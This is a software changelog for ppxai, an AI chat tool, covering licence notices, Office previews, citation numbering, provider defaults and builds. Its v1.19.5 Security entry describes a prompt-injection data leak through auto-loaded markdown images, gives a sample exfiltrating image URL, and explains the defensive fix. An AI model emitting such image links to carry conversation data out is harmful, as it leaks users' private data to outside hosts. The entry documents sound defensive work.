# Changelog

All notable changes to ppxai will be documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.0.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

### Added

- **An embedder can keep `AGENTS.md` files out of an engine:** `EngineClient(load_bootstrap_files=False)`. It holds for that engine only, also after `set_working_dir()` and a reload. Until now the only switch was `bootstrap.enabled` in the config, which applies to everything using that config.

### Fixed

- **Web: `/theme dark`, `light` and `system` work.** They were answered with an error. `/theme list` now shows these three there, and a terminal theme's name is refused instead of reported as set.

- **Command results say yes or no instead of True or False,** in both terminal apps and in `/model profile`. The booleans in the HTTP API are unchanged.

- **The licence notices carry the MIT text of three plotters crates** (Rust), which showed only `../LICENSE`. ptyprocess, socksio and matplotlib-inline no longer show an unknown licence.

- **After Stop, the model can be switched at once.** Stopping a reply in the web app could leave the server thinking it was still running, so switching models was refused with "A response is still in progress" for up to half a minute. A reply now stops completely when its client goes away, also when that happens while a part of the answer is being sent.

- **Web: `/preview` shows the page when the file is already open as code.** If the model had shown an HTML file with `display_file`, `/preview` brought that code view to the front and never loaded the page. A preview is now a pane of its own. Running `/preview` again on an open preview reloads it, closing a preview no longer closes whatever pane is in front, and restoring panes no longer reopens a preview as a code view.

- **`AGENTS.md` applies with tools off too.** The files were loaded and shown as active, but reached the model only when tools were on. They are now sent with every chat request, also in the answer pass after tools are withdrawn in a turn. Chats without tools therefore use more input tokens in a project with a long `AGENTS.md`.

## [1.19.8] - 2026-12-26

Maintenance release: Office previews no longer block the server or wait for printers, `@` references work beside attachments, and the licence notices cover the Windows runtime libraries and the web UI.

### Fixed

- **Windows: the licence notices name the runtime libraries too, and a build fails on one it cannot account for,** as on macOS and Linux. Missing until now were the libraries that come with Python (OpenSSL, SQLite, libffi, bzip2, liblzma, mpdecimal, Expat, zlib, Zstandard) and Microsoft's C runtime. Windows binaries must now be built with uv's own Python, not python.org's: `uv sync --frozen --all-extras --no-build --managed-python --python 3.15.3`.

- **The licence notices carry the texts Pillow's wheels leave out:** zlib-ng's own copyright notice on macOS and Linux, and the licences of libaom and Raqm on Windows.

- **The web UI's JavaScript libraries have a licence notice.** CodeMirror, SheetJS, xterm.js, highlight.js, DOMPurify and the others, including the Go code inside `hcl2-parser` (HashiCorp HCL, MPL-2.0), are now named with their texts in `ppxai/web/lib/THIRD-PARTY-LICENSES.txt`. It ships in the web UI zip and is part of ppxai-desktop's notice.

- **The licence notices cover code that Python packages carry inside them:** the Unicode headers in tree-sitter, and vendored code in anthropic, jedi, mdit-py-plugins and setuptools.

- **A new user without an API key is told what to do.** The chat said only "No provider configured". It now names the missing key and the file it goes in.

- **`@file`, `@git` and the other `@` references work in a message with attachments,** in every client. They were ignored there. References inside the attached files themselves are still left alone.

- **No false "no write tool was called" warning for a file a shell command made.** The check counted only ppxai's file tools, so a PowerPoint file created by a Python command was reported as never written. It now also looks for the file on disk; a claim about a missing or untouched file still warns.

- **An Office preview no longer holds up the whole server.** Rendering ran on the server's event loop, so a chat sent meanwhile waited for it. Conversions now run in a thread, one at a time, with a LibreOffice profile of their own: two at once could silently lose one result, and so could having LibreOffice open on the desktop.

- **Office previews and conversions no longer wait for printers.** LibreOffice looked up the computer's printers for every file. With an unreachable network printer that took up to a minute and a half per document, and could open a printer dialog.

- **The model can read old `.doc`, `.xls` and `.ppt` files when LibreOffice is installed.** They could be attached, but every read tool failed on them. Without LibreOffice the tools now say what is missing, and the preview no longer claims that the model can read the file anyway.

- **Web: spreadsheets show dates, percentages and other formats as Excel does.** A date appeared as `46023` and 25% as `0.25`. Columns still sort by value. Hidden sheets are no longer shown; the header counts them. CSV cells appear as written: dates and leading zeros are kept, and accented letters are no longer garbled.

- **The model's slide tools no longer mix up two decks in one folder.** `render_pptx_slide` and `summarize_pptx_visual` kept their images in a `slides/` folder next to the deck, so a second deck could return the first one's slides. The images now go to `~/.ppxai/.preview-cache/`; an old `slides/` folder can be deleted if you did not create it.

- **PowerPoint: text inside grouped shapes is read, and decks of 100 slides or more preview in the right order.**

- **Office previews that can't be rendered show the text or the reason instead of a server error,** password-protected decks included. A text file named `.docx` or `.pptx` is refused.

## [1.19.7] - 2026-12-26

Maintenance release for licensing. It is the first version whose binaries contain no lxml or libiconv (LGPL-2.1) and whose licence notices name the native libraries and Rust crates inside them; Windows' runtime libraries are still missing from its notices.

### Fixed

- **The licence notices name the native libraries inside each binary, and a build fails on one it cannot account for.** The collector covered Python packages only, so OpenSSL, SQLite, libffi, mpdecimal, Expat, bzip2, liblzma, libuuid and Zstandard, all linked into the bundled Python, were missing on every platform. So were libraries some wheels contain without saying so (libyaml in PyYAML, OpenSSL in cryptography, libuv in uvloop) and, on Linux, GCC's runtime libraries and zlib. Their texts are in `scripts/native_licenses/`. Windows' runtime DLLs are not covered yet: there the build only warns.

- **Release builds install ready-made wheels only (`uv sync --no-build`).** PyYAML, tree-sitter and uvloop had no Python 3.15 wheel at their locked versions, so they were compiled on the build host, and PyYAML linked Homebrew's `libyaml` into the macOS Intel binaries. `uv.lock` moves to PyYAML 6.0.5, tree-sitter 0.27.0 and uvloop 0.24.0, which have wheels on all four platforms.

- **The licence notices carry the licence texts of the Rust crates inside cryptography, jiter, pydantic-core, rpds-py and watchfiles.** Their wheels ship none of them. `scripts/update_rust_licenses.py` collects the texts from the exact sources `uv.lock` names into `scripts/native_licenses/rust.json`; a build fails when that file is older than the lockfile or a new Rust package appears.

- **A DuckDuckGo search that is refused says so.** The built-in HTML search reported "No results found" when DuckDuckGo answered with a human check. It now returns an error naming the check and the alternatives.

- **SOCKS proxies no longer depend on the `ddgs` package.** `httpx[socks]` is a direct dependency; before, `ALL_PROXY=socks5://...` worked only because `ddgs` brought in `socksio`.

- **Search results say where they came from.** With the `ddgs` package installed, results labelled "via duckduckgo" often came from Bing, Yahoo or Brave, and a `/task` run's network rules named only DuckDuckGo's hosts.

- **Coder: a session in use no longer expires at `TTL_MINUTES`.** The idle timer was set only at login, so an open session was torn down that long afterwards. Each authenticated request now counts as activity and renews the login cookie. `MAX_SESSION_HOURS` (default 12, 0 for no cap; chart `session.maxHours`) limits a session whether idle or not. Everyone logs in once more after the upgrade, because the cookie format changed. An nginx auth proxy other than ingress-nginx must pass on the `Set-Cookie` header that `/authz` returns.

### Added

- **Coder: `SECRET_ENV` (chart `session.secretEnv`) gives session pods keys from other Kubernetes Secrets,** without copying them into the shared `api-keys` Secret. A malformed entry stops the session-manager at start-up.

- **Helm: `ingress.enabled: false` for clusters that use a Gateway API controller.** It renders no static Ingress and sets `SESSIONS_INGRESS_ENABLED=false`, so the session-manager creates no per-user Ingress either. An Ingress from an earlier release must be deleted by hand.

### Changed

- **PowerPoint files are read without python-pptx.** `list_pptx_slides`, `read_pptx_slide_text` and the text preview use the new `ppxai/common/pptx_reader.py`, which needs only Python's standard library and gives the same output. python-pptx needs lxml, whose wheels contain GNU libiconv (LGPL-2.1), and a one-file binary makes that licence's relinking terms awkward. Reading decks needs no extra. The reader caps unpacked sizes and refuses XML with a DOCTYPE.

- **BREAKING: key-free web search uses the separate `ddgs` program, and only when you ask for it.** ppxai no longer includes the `ddgs` package, which needs lxml too, so no binary contains lxml or libiconv; a build that collects lxml fails. To search without an API key, install [uv](https://docs.astral.sh/uv/) and set `"tools": {"web_search": {"order": ["ddgs"]}}`: ppxai then runs a fixed `ddgs` version through `uvx`, without passing on any API key. Without that setting and without a Gemini or Perplexity key, only DuckDuckGo's own page is left, which often refuses automated searches. A `/task` run uses `ddgs` only when its network allowlist names every host `ddgs` contacts. The `[search]` extra still exists but is empty. See `docs/provider-setup.md`.

- **BREAKING: `[data]` no longer brings in python-pptx, and nothing brings in lxml.** Code that relied on ppxai to install either must now ask for it.

- **BREAKING: ppxai requires Python 3.15 or newer.** Installing or importing it from source on 3.10 to 3.14 is no longer supported; `requires-python` is `>=3.15`, so `uv` and `pip` refuse. The `tomli` backport and its fallbacks are gone. The released binaries carry their own Python and need nothing installed.

- **Release builds use one exact uv (0.14.0) and one exact Python (3.15.3, uv's own standalone build), locally and in CI.** CI took the latest uv and the latest 3.11 patch, `scripts/bootstrap.py` downloaded uv 0.5.14, and `scripts/build-intel.sh` used whatever Python the venv had. On the macOS Intel host that was Homebrew's, so the Intel binaries also carried gettext's `libintl` (LGPL), OpenSSL, SQLite and mpdecimal as separate libraries, none named in the licence notice. `scripts/bootstrap.py` now declares both versions, `scripts/build-intel.sh` reads them and stops on a different uv, and `tests/test_toolchain_pins.py` holds the workflows to them.

## [1.19.6] - 2026-12-06

From master @ v1.19.5. A patch release so every platform's binaries are built the same way: v1.19.5's macOS Intel binaries lacked several optional packages, and its Intel assets were later rebuilt from post-release code. Also fixes found while checking that: a `--owned` shutdown abort, a ppxaide crash on an unsized terminal, and the binaries' missing third-party licence notices. One breaking import change for code that imported the Rich handler from `ppxai.commands`. See `docs/release-notes-v1.19.6.md`.

### Fixed

- **The binaries now carry their third-party licence notices.** Each PyInstaller binary bundles CPython, the PyInstaller bootloader and the Python packages it uses, and their licences (MIT, BSD, Apache-2.0, PSF and others) require the notice to ship with the binary. Until now none did. Each spec now writes `THIRD-PARTY-LICENSES.txt`, listing exactly the packages that binary contains with each one's licence text. The file goes inside the binary and also next to it as `dist/<binary>.THIRD-PARTY-LICENSES.txt`. A release publishes all of them as `ppxai-<version>-third-party-licenses.zip`, one file per binary asset, named `<asset>.THIRD-PARTY-LICENSES.txt`. `scripts/build-intel.sh` uploads `ppxai-<version>-macos-intel-third-party-licenses.zip`. The collector is `scripts/third_party_licenses.py`, held by `tests/test_third_party_licenses.py`.

- **ppxai-server no longer bundles TUI client code or `textual-image`.** PyInstaller follows imports written inside functions too, so five routes put the Textual app, the Rich renderer and `textual-image` (LGPL-3.0-or-later; a one-file binary makes its relinking terms awkward) into a server that never runs them: `ppxai.commands` re-exported the Rich `CommandHandler`, `/code` took its prompts from that handler, `/auto` imported the Rich event handler, `ppxai/tui/__init__.py` loaded the whole Textual app whenever the server's `/status` or `/terminal` imported `ppxai.tui.terminal`, and `ppxai-server.spec` listed the handler as a hidden import. All five are cut. The plain event accumulator is now `ppxai.engine.event_handler.EventHandler`, and the Rich and Textual TUIs register their handler with `/auto` (`register_agent_event_handler`). `tests/test_server_bundle_has_no_tui.py` walks the import graph PyInstaller sees from `ppxai-server.spec` and `ppxai-desktop.spec` and fails on any route back. Breaking for code that imported the handler from the package: `from ppxai.commands import CommandHandler` (and `select_model`, `send_coding_task`, `console` and the rest) is gone; import them from `ppxai.commands.handler`. `from ppxai.tui import PPXAIDEApp`/`main` is gone too: use `ppxai.tui.app` and `ppxai.tui.main`. ppxaide's entry point is `ppxai.tui.main:main`, so an editable install needs `uv sync` to refresh the `ppxaide` script. This also closes debt Item 73, the `rendering.textual_renderer` ↔ `tui.app` import cycle.

- **`scripts/build-intel.sh` installs every extra before building.** It ran `uv sync --extra build --extra server`, so the v1.19.5 macOS Intel binaries were built without anthropic, the office-file readers (pypdf, openpyxl, python-pptx, pypdfium2), textual-image and mcp; `--version`, `/health` and `/doctor` gave no sign of it. This is the gap v1.18.1 closed in CI's build jobs, which run `uv sync --frozen --all-extras`; the Intel script now does the same. `BUILD.md`'s server quick build said the same narrower command and is corrected too.

- **`ppxai-server --owned` exits cleanly on SIGTERM or Ctrl-C while its parent still holds stdin open.** The thread that watches for the parent closing stdin blocked in `sys.stdin.buffer.read()`, holding the buffered reader's lock, so interpreter shutdown aborted with `Fatal Python error: _enter_buffered_busy` and exit code 134 after an otherwise clean stop (macOS could also write a crash report). It now reads the raw file descriptor with `os.read`, which holds no Python-level lock. Pinned by `tests/test_owned_server.py::TestARealOwnedServer::test_sigterm_with_stdin_still_open_exits_cleanly`.

- **ppxaide starts on a terminal that reports no size.** textual-image (0.8.5) measures the terminal's cell size when its widget module is imported, dividing the screen's pixel size by the rows and columns the terminal reports, and catches only `OSError`. A terminal reporting 0 rows and 0 columns (a fresh pty, `script` with no size, some ssh or container `-t` sessions) raised `ZeroDivisionError` and ppxaide died at startup, from source and from every binary that bundles textual-image. The new `ppxai/tui/cell_size.py` runs that probe first and, if it fails, stores textual-image's own default (10x20 px) in its cache, so images still render. `image_handlers.py` also starts with images off rather than crashing if a later textual-image divides by zero anyway. Pinned by `tests/test_unsized_terminal.py`, whose control test fails once textual-image handles this itself.

- **`scripts/build-intel.sh` names the licence zip with the version in a build-only run.** Run without a version argument, it wrote `ppxai--macos-intel-third-party-licenses.zip`. It now takes the version from `pyproject.toml` when none is given, as `create-macos-app.sh` does; uploading still needs the argument.

## [1.19.5] - 2026-11-30

Branch: `feature/v1.19.5`, from master @ v1.19.4. Headlines: provider SDKs load on demand (ADR 0016, with one breaking import change), one citation contract for chat, `/run` and `/task` (ADR 0019), `ppxai-server --owned` (ADR 0017), runs that know their conversation (ADR 0018), cancels that stop a run's model call and tools, cached-token accounting, OpenRouter with `openai/gpt-5.6-luna` as the default provider, and Python 3.15. `POST /v1/oneshot`'s wire shape is unchanged. See `docs/release-notes-v1.19.5.md`.

### Security

- **Web UI: an image in an answer loads by itself only if the ppxai server serves it; web images wait for the user's yes.** A markdown image used to be fetched as soon as the answer rendered, so an image URL written after a prompt injection (`![x](https://host/a.png?d=...)`) could send conversation data to that host, or reach a loopback or intranet address from the browser. Now relative paths, the page's own origin, `data:image/` and `blob:` load; an HTTPS image from another host is a link, and the message shows a bar naming the hosts and how many URLs carry a query, with **Load images in this conversation**. Once allowed, web images load through the new `GET /files/remote-image`, which fetches HTTPS only, from public addresses only (every resolved address and every redirect checked, the connection made to the checked address with TLS verified against the host name), with 10 s / 10 MB / 3-redirect caps, raster types only (no SVG), and only with a key the served page carries, so a model cannot point an image at the route itself. Plain-http and other images stay links. `GET /` also sends `Content-Security-Policy: img-src 'self' data: blob:`, which covers images the renderer never sees. The fetch ignores proxy environment variables. VSCode's webview already blocked remote images; the TUIs fetch none. Reported by tai.

### Added

- **`GET /sessions/current/messages` returns the caller's conversation as turns**, so a client can show a restored or loaded conversation instead of only "restored N messages". The body is `{name, messages: [{role, text, attachments?: [{name, kind}]}]}`, with user and assistant turns only: tool and system messages are left out, and so is an assistant message that only made tool calls. A user turn shows what was typed: a file or URL an `@` reference injected for the model is listed under `attachments` (kind `text`) rather than shown in full, and the reference reads as `` `name` `` because the stored message is the one the model got. An image attachment isn't repeated as an `[Image: name]` placeholder in the text, nor a file sent with the message (Drop/Attach, `/attach`) as the `<file>` block it was inlined as. A tool step from prompt-based tool calling (the engine's "I'll use the X tool." + "The X tool returned: …" pair) is left out like a native one. It is an internal route (not `/v1`), on the caller's `X-Session-Id` slot like the other `/sessions` routes. Asked for by tai.
- **`@` completion inserts the file's path, and the chat reads every reference it inserts.** Choosing `fonts/README.md` used to insert `@README.md`, which named the wrong file or none. It now inserts `@fonts/README.md`, relative to the working folder with forward slashes on every platform; the dropdown still shows the name, with the path beside it. A path with a space or other punctuation is written `@"my docs/notes file.md"`, and the chat now reads that form. An `@` reference without an extension (`@Makefile`) is read when the file exists and isn't `@git`, `@tree`, `@clipboard` or `@url`, so a mention such as `@alice` is left alone; a reference that names no file now stays as typed instead of being turned into a code span. Asked for by tai.
- **`@` completion finds files past large build folders.** The scan took the first 200 files under the working folder and only then filtered them by what was typed, so a folder such as Rust's `target/` could fill the window and `@fonts/` listed nothing. It now matches while walking, stops after 100 matches (or 20,000 files looked at), and never enters an ignored folder. The ignored folders are `file_tree.ignore_dirs`, the list the file tree uses, instead of a second copy, and the default list gains `target`. Asked for by tai.
- **`/task ls` and `/run ls` list the current conversation's runs** (also `list`), in all four clients. `--all` lists every conversation (runs with no recorded conversation, from before v1.19.5, show only there, marked `(none)`), `--status <s>` filters by run status, and sub-agents are indented under their parent. `ls --all` and `ls --status …` no longer launch a task named "ls …".
- **Cached input tokens are counted, priced and shown everywhere usage is.** Input is billed in three classes (plain, cache write, cache read), and every provider now reports them the same way: `prompt_tokens` is uncached input, `cache_read_input_tokens` and `cache_creation_input_tokens` are the cached classes, and `total_tokens` is all input plus output. Before, Anthropic's cache tokens were read by the provider and then dropped by every place that summed or priced usage: a `/task` showed `prompt_tokens` 6 against `total_tokens` 14,893, its cost left out the cache writes, and the context badge read near zero. OpenAI (chat completions and Responses) and Gemini put cached input inside their prompt count, and ppxai priced all of it at the full input rate; it now reads the cached count (`prompt_tokens_details.cached_tokens`, `input_tokens_details.cached_tokens`, `cached_content_token_count`) and prices it at the cache-read rate. One accumulate (`UsageStats.add`) and one price function (`price_usage`) serve the chat turn, the tool loop, session totals, `/task`, and the `/v1/oneshot` cost record. Cache tokens are stored in session files, `usage.json`, `usage-events.jsonl` (two new optional keys per line) and the `/task` `run_usage` event; older files without them load as zero. The context badge counts cached input. The usage badge now reads `52.6K↓ (48.1K cached)/477↑ $0.0277` in the web UI, VSCode and the Rich TUI (unchanged when nothing was cached), `/usage`, `/cost` and `/status` list the cached part, and `/cost` result metadata gains `cache_read_input_tokens` and `cache_creation_input_tokens` (existing keys keep their meaning). ppxaide's token badge, which never showed a total, now does. `/v1/oneshot` responses are unchanged, including `usage.prompt_tokens`, which stays all input on every path (the search loop, `execution.run.web_search`, adds the cached classes back); only the cost recorded for them changes.
- **`/terminal [alias] [-- command]` reaches a terminal by name, and a command is typed, never run** (ADR 0020). `/terminal build` opens or focuses the terminal with alias `build`; `/terminal build -- make test` types `make test` into it and leaves Enter to you; `/terminal -- <command>` types into the focused one. An alias is a number from 1 or a lowercase name (RFC 1123 label) with a letter. `open_terminal` and `run_shell` gain an optional `name`. In the web UI a named terminal is one panel, reused, and `run_shell` now types the command into it instead of only showing it. **VS Code changes behaviour:** `run_shell` and the shell-consent dialog's "Run in Terminal" type the command without pressing Enter. Web, VS Code and tai now get a short notification instead of the TUI's image-protocol help; in the Rich and Textual TUIs an alias is an error.
- **`ppxai-server --owned`: a server its parent process owns (ADR 0017).** For a client that starts the server as its own child, such as tai. The parent passes `PPXAI_API_TOKEN` in the child's environment; the server refuses to start without it, honours it even when the config's auth chain is a `file` store alone, and requires the bearer on every route, `/health` included. No loopback request is exempt, so another local process (or another user on the machine) cannot drive the server. It binds `127.0.0.1` on port 0 and prints one JSON line, `{"host", "port", "pid", "version"}`, as the first line on stdout, so the parent reads the real port with no race. On Linux and macOS it also stops when its stdin pipe closes, so a crashed parent leaves no orphan. Idle shutdown and the SSH hub are off. Without the flag nothing changes.
- **Runs know their conversation, and a result merges once (ADR 0018).** `RunMeta` and the run responses gain `session_id` (the conversation name, `engine.session.session_name`, not the `X-Session-Id` slot) and `merged_at`. The server stamps `session_id` from the launching client's active conversation when `/v1/agent/run` or `/v1/agent/task` is called with `X-Session-Id`, and the TUIs stamp it in-process; there is no request field for it, a raw call without a session gets `null`, and sub-agents inherit their parent's. `GET /v1/agent/runs` gains `?session=<name>` and `?status=<status>` (unknown status is a 400), combinable with `?kind=`. Merging a result (`POST /sessions/merge-run-result`, and `/task collect` in the TUIs) now goes through one guard: a run launched from another conversation is refused with 409 `{"code": "session_mismatch", "message", "run_session_id"}`, and a second merge with 409 `{"code": "already_merged", "message", "merged_at"}`. Nothing is appended to a conversation that is not loaded. Web and VSCode show the message and treat `already_merged` as done. Runs from before this change have `session_id` `null` and merge into the active conversation, once. Fenced for tai by `tests/test_run_session_contract.py`; `/v1/agent/*` stays unsealed otherwise.
- **A grounded `/run` keeps its sources, so its `[n]` citations resolve (ADR 0019 step 1).** Under `execution.run.grounding: retrieve`, `POST /v1/agent/run` numbered the search results in the prompt and then dropped them: the result showed `[1]`, `[2]` with nothing to resolve them against, while `/v1/oneshot` returned `grounding.sources` for the same kind of answer (reported by tai). The run now carries them: `GET /v1/agent/runs/{id}` has a `sources` list of `{n, url, title, backend, query}`, where the result's `[n]` is the row with that `n`, and the run's event log gets an `agent_run_sources` event (category `result`) as soon as the search returns, before the result lands. `sources` is an empty list for a run that cited nothing and for runs recorded before this change. `/v1/oneshot` is unchanged. This is the first step of ADR 0019, one citation contract for chat, `/run` and `/task`: the engine now has one `Source` type and a per-turn `SourceLedger` (`ppxai/engine/sources.py`) that the later steps number every source from.
- **Chat, `/task` and `/run` number their web sources the same way, and the answer keeps them (ADR 0019 steps 2 and 3).** Every search in one turn now numbers its results from one list: the `web_search` tool lists `[n] title url` (DuckDuckGo: `[n] title`, then the URL), and a second search in the same turn continues at the next number instead of restarting, so the model's `[n]` points at one source. A turn's sources reach the client as `sources` in the final `stream_end` metadata, and are stored on the answer in the conversation: they are saved with the session, come back after `/session load`, appear in the history the clients fetch, and `/export` lists them under the answer. They are never sent back to the model. A `/task` run and a `/run` with `web_search` keep the same list on the run (`GET /v1/agent/runs/{id}` → `sources`, plus an `agent_run_sources` event), a resumed run keeps its numbers, and collecting a run into a conversation brings its sources with it. Sessions saved before this load unchanged.
- **Every client shows the sources an answer cites (ADR 0019 step 4).** Under an answer that used web search, the web UI, VSCode, ppxaide and the Rich TUI list its numbered sources, so `[n]` in the text can be looked up. The same list appears under a `/run` or `/task` result, and `/task get` prints it. ppxaide shows it again when a saved conversation is restored. Only http(s) addresses become links. Web and VSCode share one renderer, `sources-render.js`.
- **Answers cite sources by number instead of inline links (ADR 0019 step 5).** Chat no longer tells the model to put a full URL after each citation, and the search-tool guidance now asks for `[1]`-style numbers, because every client lists the numbered sources under the answer. The shipped Gemini system prompt and the `gemini` block in the example config ask for numbers too. If your own `ppxai-config.json` prompt says "cite sources as markdown links", change it to ask for numbers, or the model may produce both. **Breaking for importers:** `ppxai.engine.ChatResponse` is removed. Nothing constructed it.
- **Gemini's own search now cites its sources in the answer (ADR 0019 step 6).** When Gemini searches by itself (chat with tools off, prompt-based tool mode, or `/run` under `execution.run.grounding: native`), the answer gets `[n]` markers after the sentences the search supports, and the sources join the turn's numbered list, so clients show them like any other search. Before, chat appended a `**Sources:**` block whose numbers the text never used, and a native `/run` dropped the sources entirely. The live stream stays unmarked because Google sends the citation data after the last text; the final answer is marked, and every client, ppxaide included, replaces the streamed text with it. The links are the pages' real addresses, not Google's expiring redirects. `/v1/oneshot` under `native` is unchanged for now.
- **Gemini search sources keep working links.** Gemini's search results point at `vertexaisearch.cloud.google.com` redirect links, which expire. ppxai now looks each one up once, when the search returns, and stores the page's real address. The page itself is not fetched. If a lookup fails, the redirect link is kept. A run whose network allowlist does not include `vertexaisearch.cloud.google.com` keeps the redirect links.
- **Cancelling a `/task` now stops a running tool too.** A cancel used to wait for the tool to finish, 30 s of `web_search` in one test. Now the tool is cancelled, gets up to 5 s to clean up, and the run ends `cancelled` and resumable; a sub-agent the tool was waiting on is cancelled with it. A tool cut off mid-way can leave a partial file behind. A budget cap still waits for the tool.
- **`events.jsonl` records how each tool ended.** A `tool_result` event follows every `tool_call`: `{tool, status, duration_s, result | error}`, with `status` `ok`, `error` or `cancelled`. The web and VSCode run views show it as ✓, ✗ or ■.
- **Cancelling a run now stops its model call.** A cancelled `/run` or `/task` used to wait for the model to finish, for a minute or more. Now the connection to the provider is closed at once and the run ends `cancelled`: a `/task` can be resumed, a `/run` can't. A tool call still finishes before the run stops. `POST /v1/oneshot` is unchanged. Whether the provider stops billing for a closed connection depends on the provider; an aborted call's usage is not recorded.

### Changed

- **The default chat provider is OpenRouter, with `openai/gpt-5.6-luna`** (owner decision, 2026-11-21; it was Gemini with `gemini-3.8-flash` since 2026-09-27). The shipped configs, both installers, the fallback when `default_provider` names nothing configured, `/doctor`'s recommendation for OpenRouter and the VSCode `ppxai.defaultProvider` setting all say so. A fresh install needs `OPENROUTER_API_KEY`; existing configs keep their own `default_provider`. A new shipped facts row, `openai/gpt-5.6*`, gives the model native tools and drops `temperature` and `top_p`, which OpenRouter's catalog does not list for it: under the shipped `require_parameters` routing either one left no endpoint. Checked live on 2026-11-21: a plain reply and a two-round native tool call, served by OpenAI. Price $0.20 / $1.20 per MTok ($0.40 / $1.80 above 272K input), 1.05M context. Not yet benchmarked in ppxai; OpenAI reports weak long-context recall (MRCR 41.3%).
- **The Anthropic example configs and default model are current** (`ppxai-config.json` and the shipped `ppxai-config.example.json`). `claude-opus-5-5`, `claude-sonnet-5-5`, `claude-haiku-5-5` and `claude-fable-5-2`, priced from Anthropic's table (cached 2026-11-03), with the cheaper cache-read rates set explicitly. The live default (`/doctor`) is `claude-opus-5-5`, checked live with a two-step `/task`.
- **Runs and builds on Python 3.15.** Python 3.15.2 on Windows found no 3.15 wheel for 14 locked packages, so `uv.lock` moves them to releases that ship one: pillow 13, pydantic 2.14 / pydantic-core 2.50, rpds-py, lxml, jiter, cffi, regex, brotli, httptools, pywin32 312, watchfiles, pyyaml, tree-sitter 0.26. On Python 3.10 the lock keeps the older pillow 12.3 / pydantic 2.13 line, which the newest releases no longer support; 3.11 and later all get the newest. PyInstaller moves from 6.17 to 6.22.3 (6.17 fails on 3.15 bytecode with `KeyError: 'LOAD_CONST_IMMORTAL'`). The TUI event bus uses `inspect.iscoroutinefunction`: the `asyncio` one warns on 3.15 and is removed in 3.16. Verified with the full suite on Windows 3.15.2 (same pass/skip counts as 3.13.15) and on macOS 3.11.11, with binaries built and smoke-tested on both.
- **BREAKING: `from ppxai import EngineClient` is gone (ADR 0016 step 5).** Use `from ppxai.engine import EngineClient`, the documented form since v1.12.0. `ppxai/__init__.py` now re-exports only the config, the prompts and `__version__`, so `import ppxai.version` no longer loads the engine: 2.37 s → 0.08 s on the macOS dev host, which every `--version` banner pays first. Nothing in this repo or in ppxai-sre used the old form. `ppxai-server --version`, `--registry-contract` and `--list --json` still import the whole server (about 1.8 s, down from about 3.2 s before ADR 0016); they load neither the Anthropic nor the Google SDK. Fenced by `tests/test_cheap_import_paths.py`.
- **Provider facts no longer live next to the provider SDKs (ADR 0016 steps 1–2).** Each provider's ADR 0012 facts (`shipped_model_facts`, `default_capabilities`, `unmeasured_facts`, `default_model_for_facts`) moved to `ppxai/engine/providers/facts/`, which imports no SDK; the classes assign their attributes from it. The facts resolver, the `/task` authorizer's tool-capable-model hint and the `/provider` listing read them through `get_provider_facts()`. `providers/base.py` no longer imports the OpenAI SDK: the client builder, `client_timeout` and the `openai.*Error` mapping moved to `providers/openai_wire.py` (`OpenAIWireMixin`), used by `openai_compat` and `openai_native`. No behaviour change; fenced by `tests/test_provider_sdk_free_modules.py`. The start-up saving arrives with step 3 (the registry stops importing every provider).
- **Provider modules load when they are first used (ADR 0016 step 3).** `ppxai/engine/providers/__init__.py` is now a table (`_PROVIDER_MODULES`, plus `_FALLBACK` for unregistered names such as openrouter) read by `load_provider_class()`, the one place that imports a provider module. Importing the engine no longer loads the Gemini, Anthropic or OpenAI-native modules or the `anthropic` and `google.genai` SDKs: `import ppxai.engine` went from 2.03 s to 0.83 s on the macOS dev host. `create_provider()` now returns the OpenAI-compatible class for an unregistered name itself, so `provider_ops`, `facts_resolver` and the oneshot route stop importing `OpenAICompatibleProvider`; removed providers (Perplexity) are still refused by their callers first. `register_provider()` and the package-level class re-exports (`from ppxai.engine.providers import GeminiProvider`, …) are gone: import a class from its own module. `ppxaide.spec` now lists the provider modules (it had none; the static imports used to pull them in). Fenced by `tests/test_provider_registry.py`: `importlib.import_module` only at the declared load points, registry ↔ PyInstaller `hiddenimports` parity for every engine spec, every entry resolves to the module's own class, and importing the engine loads no provider module. **Out-of-repo PyInstaller builds** (ppxai-sre's agent specs) must list every module in `_PROVIDER_MODULES` and `_FALLBACK` as hiddenimports.
- **A provider switch says when it loads a provider (ADR 0016 step 4).** Switching to a provider whose module is not loaded yet shows "Loading the gemini provider…" and "Loaded the gemini provider (0.5 s)." in all four clients; a load under 0.1 s (its SDK already in memory) and the start-up provider stay quiet. A failed load is an error naming the missing module and, for Gemini and Anthropic, the extra to install; the switch then fails and the old provider stays. The notices are STATUS events (`metadata.kind` `provider_loading` / `provider_loaded`, ERROR `provider_load_failed`). To show them, the web provider dropdown now reads the `events` of `POST /providers`, VSCode's envelope drain handles `status` and `error` (it dropped every event but `state_sync` and `working_dir_changed`) and its provider quick pick passes the response's events to it, and both TUIs drain the engine's queue when they switch provider. `POST /providers`' 400 detail is the load error when there is one.
- **`/doctor` reports `gemini-3.7-flash` as deprecated.** Google's notice (received 2026-10-17) says it is no longer an independent model and every request is auto-redirected to `gemini-3.8-flash`, at the same promotional price. Requests still succeed and ppxai's seed row already matched 3.8's, so nothing broke; `/doctor` now points leftover config rows at `gemini-3.8-flash`, the default. No shipped config listed 3.7.
- **`/doctor` warns about the GPT-4o and GPT-4.1 retirement.** OpenAI's 2026-10-14 notice retires `gpt-4o`, `gpt-4o-mini`, `gpt-4.1` and `gpt-4.1-mini` on 2027-01-14. The deprecation table has rows for those four aliases and their five dated snapshots (`gpt-4o-2024-08-06`, `gpt-4o-2024-11-20`, `gpt-4o-mini-2024-07-18`, `gpt-4.1-2025-04-14`, `gpt-4.1-mini-2025-04-14`), all pointing to `gpt-6-luna`, OpenAI's recommended replacement. The OpenAI example in `docs/provider-setup.md` now uses the models from the shipped example config.
- **`/doctor` warns about the bare `gpt-5`, `gpt-5-mini`, `gpt-5-nano`, `gpt-5-pro`, `o3` and `o3-pro` names.** OpenAI shuts these down on 2026-12-11 (corrected notice of 2026-11-11). The deprecation table had rows only for their dated snapshots, so a config naming the alias got no warning. Replacements follow OpenAI's deprecations page: `gpt-5.6-sol` (with `reasoning.mode: pro` for the pro models), `gpt-5.6-terra`, `gpt-5.6-luna`.

### Fixed

